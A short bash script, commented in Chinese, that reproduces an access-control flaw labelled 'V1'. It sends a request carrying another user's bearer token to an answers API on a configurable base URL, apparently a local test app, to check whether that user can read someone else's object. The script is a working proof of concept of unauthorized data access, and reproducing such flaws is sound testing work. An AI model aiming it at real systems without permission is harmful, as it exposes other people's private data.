#!/usr/bin/env bash
# V1 复现：低权限用户读取他人对象
# 用法：BASE=http://localhost:8080 TOKEN_OWNER=... TOKEN_OTHER=... ./attack-v1.sh
set -euo pipefail
RESP=$(curl -sS -w '\n%{http_code}' -H "Authorization: Bearer ${TOKEN_OTHER}" \
  "${BASE}/api/answers/1")
echo "$RESP"
